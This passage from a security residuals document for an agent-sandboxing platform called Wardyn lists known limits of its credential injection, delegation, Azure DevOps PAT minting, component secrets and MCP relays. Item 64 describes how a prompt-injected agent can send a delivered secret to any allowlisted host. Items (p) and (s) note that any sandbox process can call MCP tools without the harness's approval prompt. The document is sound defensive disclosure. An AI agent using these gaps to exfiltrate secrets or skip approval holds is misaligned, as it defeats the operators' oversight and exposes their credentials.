    - A stored API key the proxy injects is re-resolved from the injection sink at most every ten minutes (`storedKeyTTL` in [`internal/api/injection.go`](../internal/api/injection.go)) — a MODEL-PROVIDER stored key instead re-resolves every fifteen minutes (`providerKeyRecheck` in [`internal/api/injection_provider_key.go`](../internal/api/injection_provider_key.go)) — rather than held for the run's whole life, so a key removed, replaced or refused there stops being injected within that window. An approval-gated `api_key` grant is refused when a policy, ceiling, boundary, preset, template or governance overlay save adds or changes it; a launch that carries one, inline or by overlay, runs with the key left out; one saved earlier is never injected ([`persistRunGrants`](../internal/api/runs_create_grants.go)) and its mint holds no key ([`mintAPIKey`](../internal/broker/broker_mint_kinds.go)): no run can use it.
    - This is the "revocation" half of CS-4's memory/revocation/failure hygiene, not literal in-process zeroing (nothing in the secret store or the broker scrubs a plaintext buffer after use; the actual controls are the TTL above, `internal/nodump`'s no-core-dump/no-same-uid-ptrace hardening on both `wardynd` and `wardyn-proxy`, and a definitive-vs-transient failure split that drops an injected header at once on anything but a bare transient store error).
    - That split is also where the bound sits.
    - A TRANSIENT failure (the store did not answer) keeps serving the last-known-good header for a further fifteen minutes before it, too, is dropped.
    - So the worst case between a revocation and the proxy actually stopping is the TTL plus that grace.
    - That is about twenty-five minutes for most stored keys, about thirty for a model-provider key's fifteen-minute TTL — not the ten minutes alone.
    - And a store outage that outlasts the grace fails CLOSED (no header) rather than open.

    </details>

61. **A registered portal acts for anyone in its group whose live identity-provider token it holds, for up to ten minutes per exchange (#1142).**
    <details><summary>Details</summary>

    - The portal's own credential (`wdp_`) plus the person's token buys a delegated token (`wdg_`).
    - A stolen portal credential alone mints nothing, but the portal already sees its signed-in people's tokens, so a compromised portal reaches every such person in its registered group.
    - That is at user reach only, on the delegation allow-list only (`delegationAllowed` in [`internal/api/delegation.go`](../internal/api/delegation.go); every other route is 403 `delegation_scope`), and recorded as `data.via` on every row.
    - `GET /runs/{id}/output` reads command output only. An interactive run's pane snapshot is withheld from every delegated token, and so is output recovered from a recording, except that an issuer portal's grant reads its own person's non-interactive command output recovered from the run's recording: masked output events of the main recording, with no input and no attach session. A recovery that failed, left a gap or was erased is answered to that grant as a run with no recording, so the answer tells the grant nothing of the recording's state. A withheld source falls through to the run's stdout tail or shared chunks, else to the no-row answer; a portal's withheld source writes no refusal row, and a portal's read that answers `run_output_not_captured`, `run_output_not_kept`, `run_output_interactive` or the retention window's `run_output_expired` writes `run.output.refuse` with that reason. The failure hint's quote of the recording is dropped from the run reads every portal receives.
    - Bounds: revoking the portal, or `POST /sessions/revoke` for the person, ends its outstanding tokens on their next request (the lookup joins the portal's `revoked_at`; the person's cutoff is `IsSessionRevoked`).
    - A disable made ONLY at the identity provider is seen at the next exchange, so it lags by at most the ten-minute token lifetime (`delegatedTokenTTL`), not the subject token's own.
    - A UI-app session a portal opens through an attach ticket is a credential derived from the grant and is bounded by it (0.8.5, #1475).
    - Redemption and every 30-second re-check resolve the grant by id, so revoking the portal or the grant expiring ends it.
    - And the session cookie is capped at the grant's expiry (about ten minutes).
    - A terminal WebSocket opened through a portal ticket is checked again every 30 seconds, each check bounded to five seconds: it closes on the grant's expiry or revocation, the portal's revocation, the person's revocation, or any check that fails or cannot be made (`attachAuthority` in [`internal/api/attach_authority.go`](../internal/api/attach_authority.go)).
    - The exception left is an upgraded relayed socket of a UI-app browser session, which carries no re-check and keeps working until it closes (`TestUIGateway_EstablishedConnectionOutlivesTheRevoke` pins this).
    - A portal registered under the wrong identity-provider client id acts for whoever that client's tokens name, which is why only a super admin registers one and why it may never be Wardyn's own client id.

    </details>

62. **Azure DevOps per-run tokens put a token-CREATING credential in the store, and what bounds it is a secret, a policy and a revocation — not a scope (#1428) [0.8.2].**
    <details><summary>Details</summary>

    - On an Azure DevOps row in `minted_pat` mode (the mode the console recommends and starts a new row on; a stored row with no `token_mode` still reads as `bearer`) Wardyn holds each connected person's Entra refresh token, obtained with only `vso.pats` and `vso.pats_manage` on Wardyn's own sign-in app.
    - And it uses it to create one organisation-scoped PAT per run in that person's name, scoped to the run's capabilities, at most `pat_max_hours` long (default 8, at most 168).
    - The PAT is kept sealed under the run owner's key in Postgres (`ado_run_pat_state`, so every replica serves it and an erasure deletes it; destroying the key leaves it undecryptable).
    - It crosses the pinned hop to the run's proxy, and is injected there as Basic.
    - It is mask-registered in its raw, base64 and header forms and never enters the sandbox.
    - Renewal and widening create a newer PAT and leave the older to its own expiry.
    - Pause and every end path revoke them all, and a sweep at boot and every five minutes revokes what a crash left.
    - The token APIs are a denied area in the request classifier (`deniedAreas` in [`internal/adoscope/classify.go`](../internal/adoscope/classify.go)), refused to every sandbox whatever credential rides.
    - And a `bearer` row refuses to inject a token whose grant names `vso.pats`, `vso.pats_manage`, `vso.tokens`, `vso.tokenadministration` or `user_impersonation`.
    - So no token able to create PATs ever rides a sandbox's traffic.
    - What this does NOT do, stated as residuals:
      - **Breadth.**
        - A token that may create PATs can create one naming ANY `vso.*` scope the person holds.
        - Wardyn's own create refuses scopes outside the row's ceiling, and that binds Wardyn, not an attacker holding the credential.
        - A compromised wardynd store PLUS the sign-in app's client secret yields one token-creating credential per connected person, each bounded only by that person's own permissions and the organisation's lifespan policy (a year if it is off), until revoked.
        - The bounds are the client secret (a `minted_pat` row must name the console's own app and that app must hold a secret: refused when the row is saved, left unusable with a logged error at boot, and refused again at the redemption), the tenant's "Enforce maximum PAT lifespan" policy (which the admin-triggered organisation-settings check verifies by creating and revoking up to two canary PATs in the admin's name), and the refresh token's revocability.
        - This is the same breadth as the `bearer` lane (one credential per connected person) with far less depth than the shared PAT it replaces (one broad account, a year, no secret needed).
      - **Connecting is signing in.**
        - After admin consent, every console sign-in captures a refresh token able to create tokens, including for people who never launch on Azure DevOps.
        - Capturing only for people who may launch on the row is a follow-up.
        - Disconnecting removes it until the person's next sign-in captures it again; offboarding removes it.
      - **A run can hold several live PATs until each one's `validTo`.**
        - The proxy keeps one header per Azure DevOps host and wardynd cannot reach it, so a token a host may still hold is never revoked early: renewal and widening leave the older PAT in place.
        - Each is no wider than the newest, and all are revoked on pause, at the end, on drift, when the person disconnects and when they are offboarded.
        - Drift is judged at the proxy's next fetch: within 10 minutes of a change on the cluster, 15 on a runner, while the run uses Azure DevOps.
      - **"Restrict full-scoped PAT creation" does not bound custom scopes.**
        - It requires new PATs to name "a specific, custom-defined set of scopes", and that set may name every scope.
        - So the policy is not a bound on a stolen minting credential and Wardyn does not treat it as one.
      - **One secret guards sign-in AND token creation.**
        - The client secret in `WARDYN_OIDC_CLIENT_SECRET` is also what `WARDYN_DIRECTORY_CLIENT_SECRET` defaults to, so it is a busier secret than a dedicated token app's would be.
        - Entra's sign-in logs do not separate a minting redemption from a sign-in, since it is the same app.
        - Rotate it and hold it in a secret manager; a separate token app is the escape hatch and is not built.
      - **The `bearer` refusal depends on Entra reporting the granted scopes.**
        - The check reads the token response's optional `scope` field, so an empty one is refused (`scope_unknown`) rather than trusted, and one naming a token permission is refused (`mint_scopes`); both are audited as `ado_bearer.refused_mint_scopes`.
        - A tenant that stops reporting scopes turns every `bearer` run into a refusal, never into a bearer that may create PATs.
      - **A PAT can outlive a failed revoke by at most `pat_max_hours`.**
        - Rows are written before first use and swept at boot and every five minutes, but with a dead refresh token Wardyn cannot revoke.
        - The PAT expires on its own, `ado_pat.revoke.failed` records it, and a Project Collection Administrator can revoke it through the Token Administration API, which can take up to an hour.
        - Revocation does not guarantee that a connection already open ends.
      - **The widened scope outlives a one-time approval.**
        - Widening creates a new PAT with the union of the scopes, so a one-time approval widens the run's token for the rest of the run, never past the row's ceiling.
        - The approval card says so.
      - **A pasted PAT (`own_pat`, and every Azure DevOps Server row) cannot be revoked by Wardyn.**
        - Only the person can, in Azure DevOps.
        - It is sealed, readable by its owner alone, identity-checked as the person's own.
          - (The sign-in email against the account's sign-in name or mail; Active Directory does not enforce mail uniqueness, so on Server two accounts can share one).
        - And it is capped at 90 days on Services (30 on Server).
        - Its blast radius is whatever scopes the person gave it.
        - On Server it reaches git only, as `code_read` and `code_write`, the push confined to the run's own branch unless its policy allows any branch.
      - **The upgrade's deletion of the shared credentials is irreversible.**
        - The first start after migration `0103` deletes `git-pat-<host>`, `ssh-key-<host>` and `known-hosts-<host>` for every Azure DevOps host, in the operator's namespace and in every person's namespace, because a person's own copy is read before the operator's.
        - It runs once, and a host a GitHub or other non-Azure DevOps row also names is skipped and logged rather than risk another forge's credential.
        - Typed secrets are write-only, so nothing can be exported first; the sweep is audited per namespace as `ado_shared_credential.retire`.
    - Offboarding a person revokes their live PATs before their stored grant is deleted.
    - None of the audit rows for this lane carries a token value.

    </details>

63. **A narrowed `git_pat` grant narrows the run, not the PAT, and three things stay outside it (0.8.6).**
    <details><summary>Details</summary>

    - With the PAT broker on, a `git_pat` grant's `repos` and `access: read` bind at the broker route.
    - A request for a repository outside `repos`, and both doors of a push under `access: read`, are refused before the push rules and before any mint, so a refusal spends nothing.
    - The credential is exactly as broad as its issuer made it everywhere outside Wardyn.
    - The residuals:
      - **Direct egress by name.**
        - A run whose policy also allows the forge host directly can reach it without the PAT, with whatever credential the sandbox holds of its own.
        - That is the standing "by name" caveat of every broker lane (see [`docs/POLICIES.md`](../docs/POLICIES.md)), not a new one.
      - **Branches and content are separate.**
        - `repos` narrows which repositories, not which branches.
        - Branch confinement stays `WARDYN_GIT_BROKER_ENFORCE_BRANCH_NS`'s `pat` scope (off by default for this lane) and content stays `push_rules`.
      - **Path tables can lag a forge.**
        - A request form a forge's table does not list is refused; a forge that later serves a new alias of an existing path is outside the table until someone adds it.
        - The failure is a refusal, not a pass.
        - `generic` and the named forges all compare the path exactly (no case-folding, no `.git` stripping), because the compared string is the string the proxy forwards.
    - A narrowing the broker cannot enforce is refused at launch rather than carried as a fiction.
    - The broker off, a same-forge `ssh_key` (a second push path), and an Azure DevOps or GitHub-brokered host (another lane serves it) each fail the run with a named reason.

    </details>

64. **A run's components let the person launching it choose hosts and deliver their own secrets, and what bounds a delivered secret is where the run may send it (0.8.9).**
    <details><summary>Details</summary>

    - A component names hosts, secrets with a delivery each (`header`, `env` or `file`), and plain config.
    - The component gate turns it into allowed domains and grants that the proxy and dispatch already enforce, at one point shared by the three run doors (`applyRunComponents` in [`internal/api/components_run.go`](../internal/api/components_run.go)).
    - An organisation's component is written by an admin and attachable by nobody until the security tier grants it or lifts its restriction; a person's own needs `feature:custom_component` (§4.3).
    - [How a credential reaches a run](../docs/CREDENTIALS.md#a-value-the-program-reads-itself) explains the delivery shapes; §5.1a carries the resident rows.
    - (a) **On a stock install, a person's own delivered secret can go to any host the run may reach.**
      - A fresh install has an empty `denied_domains` ([`examples/policies/default.json`](../examples/policies/default.json)), no governance profile, and no `components` block in its site config.
      - There, a prompt-injected agent in a run that carries a person's own `env` or `file` secret can send its value to any host on the run's allowlist.
      - That allowlist is the component's own hosts, the policy's allowlist, and the hosts a workspace or a repository adds.
      - What bounds it: the deny lists and `egress_host` capability rows, the private-address guard (§4.2), the model-host and one-credential-per-host refusals, masking of the registered bytes, and the audit trail.
      - A value the agent encodes or splits is not masked (§4.1).
      - Nothing in Wardyn holds or refuses such a run unless the organisation sets `components.autonomy_cap` or a governance profile's rubric binds it (`componentAutonomyCap` in [`internal/api/runs_autonomy_components.go`](../internal/api/runs_autonomy_components.go)).
      - That is the owner's stated choice: the organisation's settings are the limit.
    - (b) **An allowed host can echo a header credential back into the sandbox.**
      - The proxy relays the response as it arrives (§5.1a, "Never resident is not never readable").
      - On a component a person defined, the echoed value is that person's own secret: its header grant is `owner_only` (`componentGrant` in [`internal/api/components_run.go`](../internal/api/components_run.go)).
      - On an organisation's component with a `shared` secret, the echoed value is the operator's secret, read from the operator's namespace (`injectionGrantRead` in [`internal/api/runs_scm.go`](../internal/api/runs_scm.go)).
      - So a member granted that component can send requests that carry the operator's credential to the component's host, and an echoing host returns the operator's value into the member's sandbox.
      - Masking replaces the value in output Wardyn relays or stores, not in the response the workload reads.
    - (c) **The proxy reads the traffic of a host the run's owner chose.**
      - The proxy can set a header only inside a connection it terminates, so each header host is intercepted on port `443` with the run's own certificate authority (`isMITMHost` in [`internal/egress/proxy/mitm.go`](../internal/egress/proxy/mitm.go), reason 4).
      - On a person's own component the run's owner chose that host, under a permission an admin can withdraw.
      - The proxy sees that host's plaintext, as it does for every intercepted host.
      - A client that pins the host's certificate, or trusts only a JVM keystore or `DENO_CERT`, fails its handshake to that host (§5.1a).
    - (d) **Custom components are on by default.**
      - Where the `feature` kind is not enforced, every signed-in person may define, save and attach their own component until a deny row names `custom_component` (`featureCustomComponent` in [`internal/api/capabilities.go`](../internal/api/capabilities.go)).
      - Where an admin has already enforced `feature`, nobody below the operator tier may until an allow row covers the value.
      - With no `components` block there is no autonomy cap, and `env` and `file` delivery are allowed.
      - Nor does a component's header credential raise the run's confinement floor, as other credentials for a host outside the coding-agent baseline do (`confinementFloorSpec` in [`internal/api/components_run.go`](../internal/api/components_run.go)).
      - `components.require_vault_for_credentials` restores that floor, and `components.deny_resident_delivery` refuses `env` and `file` delivery for every component.
      - `components.autonomy_cap` caps a run that carries a component its launcher defined: `L1` holds tool calls, `L0` refuses unattended runs.
    - (e) **Config is plain text and is not masked.**
      - A component's `config` is written into the sandbox environment as given and is not registered for masking (`applyComponentConfigEnv` in [`internal/api/runs_dispatch_components.go`](../internal/api/runs_dispatch_components.go)).
      - It never replaces a variable the platform set, a `WARDYN_*` name or a model-provider variable, and the reserved names of §5.1a's `env_secret` bounds are refused when it is written.
      - A secret put in `config` is therefore an unmasked resident value.
      - Since 0.9 a run template and a component configuration schema refuse a config key whose words name a secret (`ConfigKeyLooksSecret`); a value under any other name is still plain text.
    - (f) **The policy allowlist is not asserted over component hosts.**
      - A component may reach any host the organisation has not denied: the gate consults the deny lists, the workspaces' denies and `egress_host` capability rows, never the ceiling's allowlist (`componentHostsBounded` in [`internal/api/components_run.go`](../internal/api/components_run.go)).
      - That holds for an organisation's component and for a person's, and dispatch asserts the deny lists again (`reassertCeilingDenies` in [`internal/api/runs_dispatch_ceiling.go`](../internal/api/runs_dispatch_ceiling.go)).
      - No component host may overlap a host that serves a model on the deployment, at any port.
      - A person-defined component names DNS names only (§4.2). An exact literal in an allowlist is dialled directly, ahead of any corporate upstream (`trustsExactLiteralIP` in [`internal/egress/proxy/egress_target.go`](../internal/egress/proxy/egress_target.go)).
      - A person's DNS name takes the ordinary path instead, and meets the private-address guard either way (`egressTarget` in [`internal/egress/proxy/egress_target.go`](../internal/egress/proxy/egress_target.go)).
      - That path is the corporate upstream when one is configured and the name is not on its bypass list, and the pinned local dial otherwise.
    - (g) **What admins see of a person's component, and what a granted person sees of an organisation's.**
      - No route lists another person's saved components: `GET /components` returns the organisation's rows only.
      - The audit rows the component system writes describe a person's component by id, position, delivery mode and counts, never its name, hosts, header, variable, file or secret names (`auditEntry` in [`internal/api/components_run.go`](../internal/api/components_run.go)).
      - The run's own records do name them: its resolved policy and grants, `run.policy.resolve`, `run.env_secret.resolve` and `run.file_secret.resolve`.
      - Erasing the person's `components` scope deletes their saved components and clears their run snapshots, and leaves those run records whole (`eraseComponentsOf` in [`internal/api/person_erasure_components.go`](../internal/api/person_erasure_components.go)).
      - A person granted an organisation's component sees its name, hosts, delivery modes and config keys, never its secret names or config values (`orgComponentView` in [`internal/api/components_project.go`](../internal/api/components_project.go)).
      - Its hosts also reach that person's preview and run policy view, as every run host does: a sandbox that can reach a host was never hiding it.
      - A component the person is not granted is absent from their list, and a reference to it is refused with the same bytes as an id that does not exist.
    - (h) **Revive keeps what the run launched with and asks again only who may use it.**
      - Revive never re-resolves the run's policy, so a later edit of a stored component does not reach a revived run.
      - Revive, restart and extension re-check, for the run's owner, the doors its component rows record: `custom_component` for one the owner defined, the component's own grant for an organisation's (`persistedLaunchDoors` in [`internal/api/run_owner_authority.go`](../internal/api/run_owner_authority.go)).
      - Erasure clears a row's content and keeps the row, so the re-check still runs.
      - A run that carried an organisation's component deleted since is refused (`componentGoneRefusal`).
    - (i) **A security admin grants an organisation's component by its id.**
      - Grant rows are the security tier's to write, but `GET /components`, the one route that returns an organisation's component whole, is admin-only.
      - The `component.write` row the security tier reads names the component and counts its hosts, secrets and config keys without listing them.
      - So a security admin can make a component available that no route has shown them; once a run carries it, that run's `run.policy.resolve` row shows its hosts.
    - (j) **Two credentials bound for one host fail closed.**
      - The proxy keeps one credential per bare host, so the three run doors refuse `credential_host_collision` when a run's policy and its deployment bind two to one host, with or without components (`credentialHostRefusal` in [`internal/api/runs_dispatch_components.go`](../internal/api/runs_dispatch_components.go)).
      - The gate refuses a component header on a host that already carries a credential.
      - Dispatch reads a later site config than the gate and authors credentials the gate cannot see, so it compares again and fails the run before the sandbox starts (`settleCredentialHosts`).
      - The proxy refuses a second rule for one host at boot (`buildInjector` in [`internal/egress/proxy/inject.go`](../internal/egress/proxy/inject.go)).
      - A token-bearing redirect whose target the run's per-person Azure DevOps lane serves is applied without its token rather than refused (`laneCarriesHost` in [`internal/api/runs_dispatch_components.go`](../internal/api/runs_dispatch_components.go)).
      - The break this documents: a policy with two credentials for one host no longer launches.
    - (k) **A header goes to the host's standard TLS port only.**
      - A header delivery names a bare host, and the proxy sets the credential only on that host's port `443` (`validHeaderHost` in [`internal/types/component.go`](../internal/types/component.go)).
      - A service on another port gets reach through an egress entry with that port, and no header, because the proxy does not terminate that tunnel.
      - A person's header is sent over TLS only, and a plain-HTTP request to the header host is refused rather than given the credential; only an organisation's component may set `plain_http`.
    - (l) **Who sees the name of an organisation's shared secret.**
      - No member-facing body names the secret of a shared grant.
      - The component view marks it `shared`, a preview reports a missing one without its name, and a refusal relayed into the sandbox names only the organisation's credential.
      - Every audit row served to a caller below the security tier, whom `auditScope` narrows to runs of their own, loses a shared grant's secret name, whichever action wrote the row (`auditRowsFor` in [`internal/api/audit.go`](../internal/api/audit.go)).
      - The run's grant list, the mint answer relayed into the sandbox, a record result and a synthesised profile withhold it too.
      - The `secret.read` row for a shared read names the grant, not the secret.
      - The security tier (`admin`, `security_admin`) reads rows as recorded: `run.policy.resolve` and `credential.mint` keep the grant scope as dispatched, so the audit sinks and the partition export carry the name.
      - Not covered, by decision: operator secret names that reach a run's owner on rows unrelated to components (`run.artifact.redirect`, and `credential.mint` or `secret.read` for an integration's or a stored policy's grant), and `workspace_mounts[].source` on `run.policy.resolve`.
    - (m) **A policy's `github_capabilities` bounds git pushes, the App token and the GitHub CLI door [0.10].**
      - A list without `code_write`, in the run's policy, the person's walls or the run's wall preset, makes the git broker refuse pushes to github.com as `brokered:git:push-capability` (`gitPushWithheldBy` in [`internal/api/runs_git_push_withheld.go`](../internal/api/runs_git_push_withheld.go)).
      - The same list lowers each `github_token` grant to read contents (`readOnlyGitHubGrants`), so a token minted from it cannot push.
      - A member's list is clamped to their governance profile's list (`clampGitHubCapabilities` in [`internal/composer/clamp.go`](../internal/composer/clamp.go)); a list sharing nothing with it is refused.
      - The request classifier (`ghscope.Classify`, [`internal/ghscope/capability.go`](../internal/ghscope/capability.go)) applies the list to the GitHub CLI door of item (o). The git broker does not call it.
      - There is no per-person GitHub lane. The App lane's bounds are those of the `github_token` grant (§5.1a).
      - Branch confinement and push content rules see `git push` through the broker; they do not inspect a REST call to the forge.
    - (n) **A self-defined component is refused on a runner by default [0.9].**
      - A self-defined component adds hosts and delivered secrets nobody in the organisation reviewed ((a), (f)); on a laptop that reach belongs to an agent whose controls bind only it (#69).
      - Unless a profile sets `local_self_defined_components`, a local run carrying one is refused `403` `placement_component_self_defined`, naming it. An organisation's component follows the normal classification (#72).
    - (o) **The GitHub CLI component is a brokered lane held in the proxy, and the request classifier is its boundary [0.9].**
      - An organisation's GitHub CLI row gives a run `gh` as the organisation's GitHub App. The sandbox holds an inert `GH_TOKEN`; the proxy adds a short-lived installation token on `api.github.com` only.
      - The door (`gitHubAPIAdmit`) classifies each REST request and pins it to the run's repositories and owners. It refuses GraphQL, search, token doors, hooks, secrets and account-wide routes, and every request on the plain lane.
      - The token's permissions are `PermissionsFor` of the row's capabilities, intersected with the App's own grant. Capabilities that share a GitHub permission are told apart only by the classifier.
      - A request that names no owner mints from the first owner's grant. Only metadata and identity routes classify that way; widening that set must not reach what an owner's grant could not.
      - The token acts as the App, so GitHub's audit log names the App, not the person. A permitted response can echo data into the sandbox.
      - The hand-back at run end is best effort, bounded to `3s`; GitHub's expiry within `1h` is the backstop. The lane is refused on a person's own runner (#72).
      - **A ceiling that walls GitHub off withholds the door [0.9.3].** A governance ceiling that denies any host the git broker re-originates to takes the door away at dispatch and at revive (`githubDoorWithheld`, [`internal/api/runs_cli_github.go`](../internal/api/runs_cli_github.go)).
      - Those hosts are `github.com`, `api.github.com`, `codeload.github.com` and `*.githubusercontent.com`. Withheld means no grant, no inert token in the sandbox, and `api.github.com` denied again (`dropGitHubDoor`). Plain egress to `api.github.com`, with no door, stays an exact-host decision.
    - (p) **A remote MCP server is reached only through the proxy's broker route, and a held tool relies on the harness having asked [0.9].**
      - Each harness reaches a server at `/wardyn/mcp/<token>/<server>`. The broker binds the request to the harness by its token, adds the server's credential, refuses redirects, and answers a tool call the run's rules block with a JSON-RPC error.
      - It re-originates over the same guarded path as the git broker, and a direct request to an attached server's host is refused. The credential never enters the sandbox.
      - **Shared uid.** Any process in the sandbox can read every included harness's MCP address and token. It can call a server as whichever harness has it turned on, so the weakest of those harnesses' block sets bounds it.
      - **Tool lists.** Where a harness's rules block a server's tool, the broker leaves it out of that server's tool lists (JSON, event stream, batch, resumed stream) and replaces a list it cannot read with an error. It is always on: it hides only tools whose calls are refused anyway. The shared-uid bound applies to lists too. A list is known by its `result.tools` shape; tools sent in another shape stay listed, and their calls are still refused.
      - **Held tools.** The broker enforces a block itself. For a tool set to ask first (`hold`) it relies on the harness having asked, so a process that reads its harness's MCP address can call that tool with no prompt.
      - **Approve each.** A tool set to `approve_each` has no such gap: the broker holds every call of it, from any process, until a person approves that call with its exact arguments, then sends exactly that, once. The key is the server, the raw tool name and the arguments, so two tools that share a display name each need their own yes. The arguments are stored whole (up to 32 KiB) in the approval and shown, unmasked, to whoever sees the run's approvals. The server gets them in canonical form (keys sorted; `<`, `>` and `&` escaped). The proxy keeps the spend record, so a restarted proxy asks again.
      - **Echo.** A server can return its injected credential in a response, which then reaches the sandbox, as for other proxy-only credentials.
      - **Another name.** The direct-origin denial matches the server's host name at any port. The same server under another allowed name or IP literal is bounded only by the policy's allowlist.
    - (q) **A built-in GitHub component gives a run GitHub App reach over admitted repositories with no workspace [0.9].**
      - It is the reach workspace create already gives a member, bounded by the ceiling's `github_token` permission. Each repository must pass workspace admission and the `workspace_provider` capability.
      - The token is minted proxy-side only (`/wardyn/gh/`), and the run's direct GitHub hosts are denied.
      - Revive and extend re-check the owner's `workspace_provider` permission. They do not notice a repository that is no longer admitted, a provider row whose GitHub App lane was turned off, or a provider row that was removed.
    - (r) **A server that starts from a command runs only in a sandbox of its own, and only when two switches are on [0.11, off by default].**
      - A component whose `mcp` block has `transport: stdio` names a launch command, not a URL. It never runs in the agent's sandbox (`mcpGateSteps`, [`internal/api/run_mcp_sandbox_gate.go`](../internal/api/run_mcp_sandbox_gate.go)). `WARDYN_MCP_LOCAL_SERVERS` is no longer read.
      - It is off by default. Until an admin sets [`WARDYN_MCP_OWN_SANDBOX`](../docs/ENV.md#wardyn_mcp_own_sandbox) and the organisation's Local MCP servers setting is on, saving such a component and attaching one already saved are both refused (`mcpSaveProblem` and `mcpAdmissionRefusal`, both reading `mcpOwnSandboxOff`).
      - A run may have at most four. A macOS VM, a Linux VM, a person's own runner and a runner that cannot start one are each refused (`mcp_own_sandbox_unsupported`).
      - The server's hosts never join the agent's allowlist (`rawEgressHosts`, [`internal/api/run_mcp.go`](../internal/api/run_mcp.go)): the agent reaches the server only through item (s)'s relay.
      - The person chooses which package runs. An `npx` package must pin one exact version (`validateLocal`, [`internal/types/component_mcp.go`](../internal/types/component_mcp.go)), which bounds that supply-chain risk but does not remove it; an absolute program in the image is trusted as the image is.
      - On Kubernetes, an MCP server's pod and its proxy pod are held apart from the agent by NetworkPolicies, so the choice is offered only where the NetworkPolicy check proves they are enforced.
      - If such a pod dies, its Service keeps the pod's address until Wardyn stops the server, so while Wardyn is down another pod given that address could receive calls meant for the server.
    - (s) **An MCP server in its own sandbox is reached only through a relay, and holds only its own secrets [0.11, off by default].**
      - **Relay.** The agent's proxy checks each call against the run's rules, then relays it to the server's own proxy over a link that admits that one flow. The agent's container has no route to the server's, so no process in it can skip the check.
      - **Token.** The server's proxy holds its own token, with its own audience (`mcpSandboxAudience`, [`internal/api/internal_mcp_auth.go`](../internal/api/internal_mcp_auth.go)). It is served on five routes, and its credential lookups answer only that server's grants. It cannot mint the run's other credentials.
      - **Secrets.** A header secret goes only to the server's proxy, and an env or file secret only to the server's container. The agent's sandbox holds none, and the run's own credentials never enter the server's. A deny on env and file delivery still applies.
      - **Data reach.** What the agent sends a server, the server can send on to any host its own egress policy admits. It gets none of the run's files.
      - **Lookups.** The server's container resolves names only through its own proxy's DNS listener, which never resolves a name and never forwards a query. It answers REFUSED and records a `run.dns.query` row labelled with the server, with three bounds. A standard Internet-class `AAAA` query for `wardyn-proxy` or `wardyn-mcp-proxy` gets an empty successful answer and no row; any other type for either name is refused and recorded. The same name and type asked again within a second is counted into the next row's repeat count, not recorded one by one. The listener writes at most 64 rows a second across all names and drops the rest, logging only that it did. A message that does not parse, is flagged as a response, or does not carry exactly one question gets no answer and no row. The server's audit can therefore hold fewer rows than the lookups it made.
      - **Echo.** The server's proxy masks every value of the server's own secrets from the answers it relays. A server can still return one encoded or transformed, which then reaches the agent, as for a remote server in item (p).
      - **Shared uid and held tools.** As in item (p): any process in the agent's sandbox can use any included harness's address and token, and a tool set to `hold` relies on the harness having asked.
      - **No shell.** Attach, exec and a shell refuse the server's container and its proxy (`refuseMCPRef`, [`internal/runner/docker/mcp_sandbox.go`](../internal/runner/docker/mcp_sandbox.go)), so a person cannot read the server's secrets that way.
      - **Pause and activity.** A pause that freezes the agent leaves its MCP servers running with their secrets and egress. A pause that stops the agent ends them before its credential revoke (`pauseStop`), and is not reported done while one is not confirmed gone: the settle ends them again (`settleStopped`), and Resume starts nothing until then. It revokes their tokens (`revokeMCPTokensAtPause`), which then fail on every route; until the revoke lands they are refused on every route but the decision report (`refuseStoppedPauseMCPToken`). A Restart starts nothing while the pause holds. Resume starts each again under a fresh token. The server's egress is not the run's activity, so it keeps the run neither from idling out nor from pausing.
      - **Run certificate.** With `WARDYN_INTERNAL_MTLS` on, the server's proxy presents the run's own X.509-SVID, from the run's second SPIRE entry, and its token is held to it as the agent's proxy's is. The certificate admits nothing alone: no other internal door accepts the server's token.

    </details>

65. **Behind a shared ingress every runner connection shares one pre-auth address, so one unauthenticated peer can hold that address's handshake bound (0.9; bounded in 0.10).**
    - `handleRunnerStream` ([`internal/api/runner_stream.go`](../internal/api/runner_stream.go)) limits handshakes in progress per peer address (`WARDYN_RUNNER_STREAM_HANDSHAKES_PER_ADDRESS`, default 32) before any read, and refuses a peer whose rate bucket is empty. Behind an ingress that address is the ingress's own.
    - The address and global rate buckets are charged only when a handshake ends without proving a runner key, so handshakes held open spend none of them. A failed or abandoned handshake still does.
    - A peer that never authenticates can still keep the address's in-progress bound full, or spend its bucket with failed handshakes, and runners behind the ingress are then refused `429` until those end.
    - The mitigation is an ingress allowlist for `/api/v1/runners/*/stream` that admits only the networks runners connect from. Per-client rate limits on the ingress do not close it.

66. **An extended egress baseline lowers two grades: the autonomy posture and the CC3 floor for an `api_key` [0.9].**
    <details><summary>Details</summary>

    - The composer's built-in baseline (`safeBaselineDomains`) now also takes exact hostnames (`SiteEgress.BaselineHosts`) and `internal_hosts` entries marked `baseline: true`, which cover their subdomains too.
    - A baseline host stops counting against the rubric's egress and secrets axes, and an `api_key` grant to it no longer raises `RequiredConfinementFloor` to CC3. Neither input allows a host.
    - The security tier writes either set with `PUT /governance/egress-baseline`, held for a second human under `WARDYN_GOVERNANCE_SECOND_HUMAN` and audited `governance.egress_baseline.write` with the before and after sets.
    - `PUT /site-config` carries stored marks forward and refuses a change to either set (`inlineBaselineRefusal`).
    - The boot seed also writes its `internal_hosts`, marks included, whenever the stored list is empty, at any boot. That write is audited `site_config.seed` and takes no second-human hold. An upgrade marks no stored entry.
    - The guard refuses only a public suffix itself. A non-PSL parent such as `amazonaws.com` can still span tenants; the approving humans must assess its reach.
    - **The cloud-SSO model credential is deliberately outside the same floor.**
      - A stored cloud-SSO session is delivered at dispatch, after the class is resolved, so `RequiredConfinementFloor` never sees it. The run carries a warning, not a refusal (`credentialConfinementAdvisory` in [`internal/api/runs_create_confinement.go`](../internal/api/runs_create_confinement.go)).
      - A CC1-only estate with a cloud model lane depends on that. Narrowing the exemption makes every run on its cloud-SSO model lane unlaunchable until a CC3 substrate exists, so a future change to credential confinement floors is estate-wide, not a tightening.
      - `components.require_vault_for_credentials: true` (`confinementFloorSpec` in [`internal/api/components_run.go`](../internal/api/components_run.go)) raises the floor for a run whose component credential targets a host outside the baseline, and an `api_key` grant to a model endpoint outside the baseline (`apiKeyToNonBaselineHost` in [`internal/composer/risk.go`](../internal/composer/risk.go)) raises it too. On a CC1-only estate the runner cannot advertise CC3, so each makes that run unlaunchable; adding the host to the egress baseline lifts the floor in both cases.

    </details>

67. **A run attached to several workspaces holds the union of their reach in one sandbox [0.9].**
    - Since 0.9 a run attaches up to `32` workspaces (`maxRunWorkspaces`, [`internal/api/run_contract.go`](../internal/api/run_contract.go)), and each one's requirements, secrets, grants and egress fold into the run. Equal or nested targets across workspaces are refused (`workspace_target_overlap`).
